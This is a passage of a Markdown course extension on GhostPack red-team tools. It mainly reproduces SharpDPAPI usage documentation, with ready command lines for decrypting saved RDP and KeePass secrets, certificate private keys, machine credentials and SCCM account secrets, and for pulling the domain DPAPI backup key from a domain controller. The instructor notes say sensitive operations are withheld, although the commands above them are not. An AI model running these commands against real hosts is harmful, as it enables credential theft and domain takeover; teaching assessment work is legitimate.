The `/unprotect` flag will use CryptUnprotectData() to decrypt any saved RDP passwords, _if_ the command is run from the user context who saved the passwords. This can be done from an _unprivileged_ context, without the need to touch LSASS. For why this approach isn't used for credentials/vaults, see Benjamin's [documentation here](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager-saved-credentials#problem).

A specific RDCMan.settings file, .RDC file (or folder of .RDG files) can be specified with `/target:FILE` or `/target:C:\Folder\`. If a file is specified, {GUID}:SHA1 values (or `/unprotect`) are required, and if a folder is specified either a) {GUID}:SHA1 values must be supplied or b) the folder must contain DPAPI masterkeys and a /pvk domain backup key must be supplied.

This command will decrypt any saved password information from both the RDCMan.settings file and any .RDG files referenced by the RDCMan.settings file.

Using `/unprotect` to decrypt any found passwords:

```
C:\Temp>SharpDPAPI.exe rdg /unprotect
```

Using domain {GUID}:SHA1 masterkey mappings:

```
C:\Temp>SharpDPAPI.exe rdg {8abc35b1-b718-4a86-9781-7fd7f37101dd}:ae349cdd3a230f5e04f70fd02be69e2e71f1b017
```

Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
C:\Temp>SharpDPAPI.exe rdg /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```

##### keepass

The **keepass** command will search for KeePass ProtectedUserKey.bin files for the current user (or if elevated, all users) and either a) decrypt them with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

The `/unprotect` flag will use CryptUnprotectData() to decrypt the key bytes, _if_ the command is run from the user context who saved the passwords. This can be done from an _unprivileged_ context, without the need to touch LSASS. For why this approach isn't used for credentials/vaults, see Benjamin's [documentation here](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager-saved-credentials#problem).

A specific ProtectedUserKey.bin file, .RDC file (or folder of .RDG files) can be specified with `/target:FILE` or `/target:C:\Folder\`. If a file is specified, {GUID}:SHA1 values (or `/unprotect`) are required, and if a folder is specified either a) {GUID}:SHA1 values must be supplied or b) the folder must contain DPAPI masterkeys and a /pvk domain backup key must be supplied.

Decrypted key file bytes can be used with the [modified KeePass version in KeeThief](https://github.com/GhostPack/KeeThief/tree/master/KeePass-2.34-Source-Patched).

Using `/unprotect` to decrypt any found key material:

```
C:\Temp> SharpDPAPI.exe  keepass /unprotect
```

##### certificates

The **certificates** command will search user encrypted DPAPI certificate private keys a) decrypt them with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys, which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

The `/unprotect` flag will use CryptUnprotectData() to decrypt private keys, _if_ the command is run from the user context whose certificates you are trying to access. This can be done from an _unprivileged_ context, without the need to touch LSASS. For why this approach isn't used for credentials/vaults, see Benjamin's [documentation here](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager-saved-credentials#problem).

A specific certificate can be specified with `/target:FILE` or `/target:C:\Folder\`. In both cases, {GUID}:SHA1 values (or `/unprotect`) are required or b) the folder must contain DPAPI masterkeys and a /pvk domain backup key must be supplied.

By default, only private keys linkable to an associated installed certificate are displayed. The `/showall` command will display ALL decrypted private keys.

Use the `/cng` flag for CNG private keys (default is capi).

Using domain {GUID}:SHA1 masterkey mappings:

```
C:\Temp> SharpDPAPI.exe certificates {dab90445-0a08-4b27-9110-b75d4a7894d0}:C23AF7432EB513717AA...(snip)
```

Using `/unprotect` to decrypt any found user certificates:

```
C:\Temp> SharpDPAPI.exe certificates /unprotect
```

Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
C:\Temp>SharpDPAPI.exe certificates /pvk:HvG1sAAAAAABAAAAAAAAAAAAAACU...(snip)...
```

##### triage

The **triage** command runs the user [credentials](https://github.com/GhostPack/SharpDPAPI#credentials), [vaults](https://github.com/GhostPack/SharpDPAPI#vaults), [rdg](https://github.com/GhostPack/SharpDPAPI#rdg), and [certificates](https://github.com/GhostPack/SharpDPAPI#certificates) commands.

#### Machine Triage
##### machinemasterkeys

The **machinemasterkeys** command will elevated to SYSTEM to retrieve the DPAPI_SYSTEM LSA secret which is then used to decrypt any found machine DPAPI masterkeys. It will return a set of masterkey {GUID}:SHA1 mappings.

Local administrative rights are needed (so we can retrieve the DPAPI_SYSTEM LSA secret).

```
C:\Temp>SharpDPAPI.exe machinemasterkeys
```

##### machinecredentials

The **machinecredentials** command will elevated to SYSTEM to retrieve the DPAPI_SYSTEM LSA secret which is then used to decrypt any found machine DPAPI masterkeys. These keys are then used to decrypt any found machine Credential files.

Local administrative rights are needed (so we can retrieve the DPAPI_SYSTEM LSA secret).

```
C:\Temp>SharpDPAPI.exe machinecredentials
```

##### machinevaults

The **machinevaults** command will elevated to SYSTEM to retrieve the DPAPI_SYSTEM LSA secret which is then used to decrypt any found machine DPAPI masterkeys. These keys are then used to decrypt any found machine Vaults.

Local administrative rights are needed (so we can retrieve the DPAPI_SYSTEM LSA secret).

```
C:\Temp>SharpDPAPI.exe machinevaults
```

##### certificates /machine

The **certificates /machine** command will use the machine certificate store to look for decryptable machine certificate private keys. `/mkfile:X` and `{GUID}:masterkey` are usable with the `/target:\[file|folder\]` command, otherwise SharpDPAPI will elevate to SYSTEM to retrieve the DPAPI_SYSTEM LSA secret which is then used to decrypt any found machine DPAPI masterkeys. These keys are then used to decrypt any found machine system encrypted DPAPI private certificate keys.

By default, only private keys linkable to an associated installed certificate are displayed. The `/showall` command will display ALL decrypted private keys.

Local administrative rights are needed (so we can retrieve the DPAPI_SYSTEM LSA secret).

```
C:\Temp>SharpDPAPI.exe certificates /machine
```

##### machinetriage

The **machinetriage** command runs the user [machinecredentials](https://github.com/GhostPack/SharpDPAPI#machinecredentials), [machinevaults](https://github.com/GhostPack/SharpDPAPI#machinevaults), and [certificates /machine](https://github.com/GhostPack/SharpDPAPI#certificates--machine) commands.

#### Misc

##### ps

The **ps** command will describe/decrypt an exported PSCredential clixml. A `/target:FILE.xml` _must_ be supplied.

The command will a) decrypt the file with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys, which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

The `/unprotect` flag will use CryptUnprotectData() to decrypt the credenial .xml without masterkeys needed, _if_ the command is run from the user context who saved the passwords. This can be done from an _unprivileged_ context, without the need to touch LSASS. For why this approach isn't used for credentials/vaults, see Benjamin's [documentation here](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager-saved-credentials#problem).

Decrypt an exported credential .xml using CryptProtectData() (the `/unprotect` flag):

```
PS C:\Temp> $SecPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force
PS C:\Temp> New-Object System.Management.Automation.PSCredential('TESTLAB\user', $SecPassword) | Export-CLIXml C:\Temp\cred.xml
PS C:\Temp> .\SharpDPAPI.exe ps /target:C:\Temp\cred.xml /unprotect
```

Using domain {GUID}:SHA1 masterkey mappings:

```
PS C:\Temp> $SecPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force
PS C:\Temp> New-Object System.Management.Automation.PSCredential('TESTLAB\user', $SecPassword) | Export-CLIXml C:\Temp\cred.xml
PS C:\Temp> .\SharpDPAPI.exe ps /target:C:\Temp\cred.xml "{0241bc33-44ae-404a-b05d-a35eea8cbc63}:E7E4818
```


Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
PS C:\Temp> $SecPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force
PS C:\Temp> New-Object System.Management.Automation.PSCredential('TESTLAB\user', $SecPassword) | Export-CLIXml C:\Temp\cred.xml
PS C:\Temp> .\SharpDPAPI.exe ps /target:C:\Temp\cred.xml /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```

##### blob

The **blob** command will describe/decrypt a DPAPI blob. A `/target:<BASE64|blob.bin>` _must_ be supplied.

The command will a) decrypt the blob with any "{GUID}:SHA1" masterkeys passed, b) a `/mkfile:FILE` of one or more {GUID}:SHA1 masterkey mappings, c) use a supplied DPAPI domain backup key (`/pvk:BASE64...` or `/pvk:key.pvk`) to first decrypt any user masterkeys (a la **masterkeys**), or d) a `/password:X` to decrypt any user masterkeys, which are then used as a lookup decryption table. DPAPI GUID mappings can be recovered with Mimikatz' `sekurlsa::dpapi` command.

The `/unprotect` flag will use CryptUnprotectData() to decrypt the blob without masterkeys needed, _if_ the command is run from the user context who saved the passwords. This can be done from an _unprivileged_ context, without the need to touch LSASS. For why this approach isn't used for credentials/vaults, see Benjamin's [documentation here](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager-saved-credentials#problem).

Decrypt a blob using CryptProtectData() (the `/unprotect` flag):

```
C:\Temp>SharpDPAPI.exe blob /target:C:\Temp\blob.bin /unprotect
```

Using domain {GUID}:SHA1 masterkey mappings:

```
C:\Temp>SharpDPAPI.exe blob /target:C:\Temp\blob2.bin {0241bc33-44ae-404a-b05d-a35eea8cbc63}:E7E481877B9D51C17E015EB3C1F72FB887363EE3
```

Using a domain DPAPI backup key to first decrypt any discoverable masterkeys:

```
C:\Temp>SharpDPAPI.exe blob /target:C:\Temp\blob2.bin /pvk:HvG1sAAAAAABAAAAAAAAAAAAAAC...(snip)...
```

##### backupkey

The **backupkey** command will retrieve the domain DPAPI backup key from a domain controller using the **LsaRetrievePrivateData** API approach [from Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/2fd09bbef0754317cd97c01dbbf49698ae23d9d2/mimikatz/modules/kuhl_m_lsadump.c#L1882-L1927). This private key can then be used to decrypt master key blobs for any user on the domain. And even better, the key never changes ;)

Domain admin (or equivalent) rights are needed to retrieve the key from a remote domain controller.

The `/nowrap` flag will prevent wrapping the base64 key on display.

This base64 key blob can be decoded to a binary .pvk file that can then be used with Mimikatz' **dpapi::masterkey /in:MASTERKEY /pvk:backupkey.pvk** module, or used in blob/file /pvk:X form with the **masterkeys**, **credentials**, or **vault** SharpDPAPI commands.

By default, SharpDPAPI will try to determine the current domain controller via the **DsGetDcName** API call. A server can be specified with `/server:COMPUTER.domain.com`. If you want the key saved to disk instead of output as a base64 blob, use `/file:key.pvk`.

Retrieve the DPAPI backup key for the current domain controller:

```
C:\Temp>SharpDPAPI.exe backupkey
```

Retrieve the DPAPI backup key for the specified DC, outputting the backup key to a file:

```
C:\Temp>SharpDPAPI.exe backupkey /server:primary.testlab.local /file:key.pvk
```

##### search

The **search** command will search for potential DPAPI blobs in the registry, files, folders, and base64 blobs. Usage:

```
SharpDPAPI.exe search /type:registry [/path:HKLM\path\to\key] [/showErrors]
SharpDPAPI.exe search /type:folder /path:C:\path\to\folder [/maxBytes:<numOfBytes>] [/showErrors]
SharpDPAPI.exe search /type:file /path:C:\path\to\file [/maxBytes:<numOfBytes>]
SharpDPAPI.exe search /type:base64 [/base:<base64 string>]
```

The `search` command works by searching for the following bytes, which represent the header (Version + DPAPI provider GUID) of DPAPI blob structure:

```
0x01, 0x00, 0x00, 0x00, 0xD0, 0x8C, 0x9D, 0xDF, 0x01, 0x15, 0xD1, 0x11, 0x8C, 0x7A, 0x00, 0xC0, 0x4F, 0xC2, 0x97, 0xEB
```

The search command has different arguments depending on the data type being scanned. To designate the data type, use the `/type` argument specifying `registry`, `folder`, `file`, or `base64`. If the `/type` argument is not present, the command will search the registry by default.

When searching the registry with no other arguments, the command will recursively search the HKEY_LOCAL_MACHINE and HKEY_USERS hives. Use `/path` parameter to specify a root to key to search from (e.g. `/path:HKLM\Software`) and use the `/showErrors` argument to display errors that occuring during enumeration.

When searching a file or folder, specify a path with `/path:C:\Path\to\file\or\folder` and optionally use `/maxBytes:<int>` to specify the number of bytes to read from each file (default: 1024 bytes). The command will read the bytes from the beginning of the file and search for DPAPI blobs. Use `/showErrors` to display an errors that occur during enumeration.

When searching a base64 blob, specify the base64-encoded bytes to scan with the `/base64:<base64 str>` parameter.

##### SCCM

If elevated on a machine that is an SCCM client, if the SCCM environment is configured with a Network Access Account (NAA), the system master key-protected DPAPI blobs containing the NAA credentials can be retrieved via WMI; The **SCCM** command will query the blobs via WMI, retrieve the system master keys, and decrypt the blobs.

### Reporting

Recommended report language:

```text
DPAPI review identified categories of protected material present on the host. No raw protected values, decrypted secrets, private keys, or credential material are included in the report. Evidence was stored in the high-sensitivity evidence folder according to the rules of engagement.
```

### SharpDPAPI sources

- SharpDPAPI repository: https://github.com/GhostPack/SharpDPAPI
- SharpDPAPI documentation: https://docs.specterops.io/ghostpack-docs/SharpDPAPI-mdx/compilation
- Microsoft DPAPI overview: https://learn.microsoft.com/windows/win32/seccng/data-protection


---

## Decision tree: What tool should I use?

```mermaid
flowchart TD
    A["Assessment question"] --> B{"Need local host posture?"}
    B -- Yes --> C["Seatbelt"]
    B -- No --> D{"Need local privilege misconfiguration leads?"}
    D -- Yes --> E["SharpUp"]
    D -- No --> F{"Need Kerberos ticket visibility?"}
    F -- Yes --> G["Rubeus + native klist"]
    F -- No --> H{"Need AD CS review?"}
    H -- Yes --> I["Certify"]
    H -- No --> J{"Need DPAPI exposure awareness?"}
    J -- Yes --> K["SharpDPAPI concept and instructor-controlled validation"]
    J -- No --> L["Use Windows-native tooling or another course extension"]

    G --> M{"Ticket manipulation or credential-derived operation?"}
    M -- Yes --> N["<NOT SAFE FOR WORK>"]
    M -- No --> O["Evidence summary and native validation"]

    I --> P{"Certificate request or authentication operation?"}
    P -- Yes --> Q["<NOT SAFE FOR WORK>"]
    P -- No --> R["Template and CA enumeration"]

    K --> S{"Secret recovery or backup key operation?"}
    S -- Yes --> T["<NOT SAFE FOR WORK>"]
    S -- No --> U["Exposure-category documentation"]
```

Use the decision tree as a routing aid. The best tool is the one that answers the current assessment question with the smallest reasonable evidence footprint.

---

## Sources

### GhostPack and tool documentation

- SpecterOps open-source tools documentation: https://docs.specterops.io/
- GhostPack overview blog: https://specterops.io/blog/2018/07/24/ghostpack/
- Seatbelt documentation: https://docs.specterops.io/ghostpack-docs/Seatbelt-mdx/overview
- Seatbelt repository: https://github.com/GhostPack/Seatbelt
- Rubeus repository: https://github.com/GhostPack/Rubeus
- Rubeus introduction: https://specterops.gitbook.io/ghostpack/rubeus/introduction
- Certify documentation: https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/overview
- Certify repository: https://github.com/GhostPack/Certify
- SharpUp documentation: https://docs.specterops.io/ghostpack-docs/SharpUp-mdx/overview
- SharpUp repository: https://github.com/GhostPack/SharpUp
- SharpDPAPI documentation: https://docs.specterops.io/ghostpack-docs/SharpDPAPI-mdx/compilation
- SharpDPAPI repository: https://github.com/GhostPack/SharpDPAPI

### Microsoft references

- Kerberos authentication overview: https://learn.microsoft.com/windows-server/security/kerberos/kerberos-authentication-overview
- `klist` command: https://learn.microsoft.com/windows-server/administration/windows-commands/klist
- Active Directory Certificate Services: https://learn.microsoft.com/windows-server/networking/core-network-guide/cncg/server-certs/server-certificate-deployment
- Data Protection API: https://learn.microsoft.com/windows/win32/seccng/data-protection
- Sysinternals AccessChk: https://learn.microsoft.com/sysinternals/downloads/accesschk
- Sysinternals Autoruns: https://learn.microsoft.com/sysinternals/downloads/autoruns

### AD CS research

- Certified Pre-Owned whitepaper: https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf
---

## Source Instructor Notes

Use this course extension as a controlled reference. The placeholders are intentional. They identify capability categories students should understand conceptually while preventing the Markdown file from becoming an operational guide for credential access, ticket abuse, certificate abuse, or DPAPI secret recovery.

Recommended course handling:

- keep executable examples focused on enumeration and validation;
- keep sensitive areas as instructor-led discussion;
- use lab-only demonstrations where policy permits;
- use sanitized output in student handouts;
- require students to explain findings in business and defensive terms;
- do not grade students on copying tool syntax for high-impact operations.
